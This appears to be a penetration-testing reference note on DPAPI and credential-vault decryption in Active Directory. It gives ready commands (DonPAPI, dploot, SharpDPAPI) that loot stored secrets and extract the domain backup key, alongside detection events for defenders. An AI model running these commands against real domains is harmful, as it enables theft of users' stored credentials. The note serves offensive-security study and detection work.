---
note_id: AD-3-03
title: "DPAPI / credential-vault decryption"
type: technique
phase: cred
mitre: [T1555]
impact_tier: standard
state_modifying: false
tools: [mimikatz, dploot, donpapi]
canvas_node_id: e26588096f5b
tags: [active-directory, technique, phase/cred, mitre/T1555]
aliases: ["DPAPI / credential-vault decryption"]
---

# DPAPI / credential-vault decryption

**MITRE:** `T1555`  |  **Phase:** `cred`  |  **Tools:** `mimikatz`, `dploot`, `donpapi`
> **Detection:** DPAPI master-key access events.

---

### Affected object / attribute
**DPAPI master keys / domain backup key** on the DC.

### Concept (deep)
DPAPI protects user/machine secrets. The **domain DPAPI backup key** (DA-held) decrypts **any user’s** DPAPI master keys; alternatively decrypt in-user-context or machine context (SYSTEM).

### Exhaustive commands
```bash
# ── Remote DPAPI looting ─────────────────────────────────────────────
DonPAPI.py corp.local/administrator:'Password123!'@10.10.10.5

# ── Retrieve the domain backup key ──────────────────────────────────
dploot backupkeys -u administrator -p 'Password123!' -d corp.local -t 10.10.10.5

# ── DSInternals backup key (on DC) ──────────────────────────────────
SharpDPAPI.exe backupkey /server:DC01
```

### Detection
Access to `%APPDATA%\Microsoft\Protect`; **4662** on the `BCKUPKEY` container; backup-key export audit.

---

## Connections
- **Parent MOC:** [[03 - Credential Access]]
- **Upstream / Prerequisites:** [[M2 - Domain Foothold]] *(user vaults)*
- **Tools Used:** [[mimikatz]], [[dploot]], [[DonPAPI]]
- **Visual Map:** [[AD.canvas]]
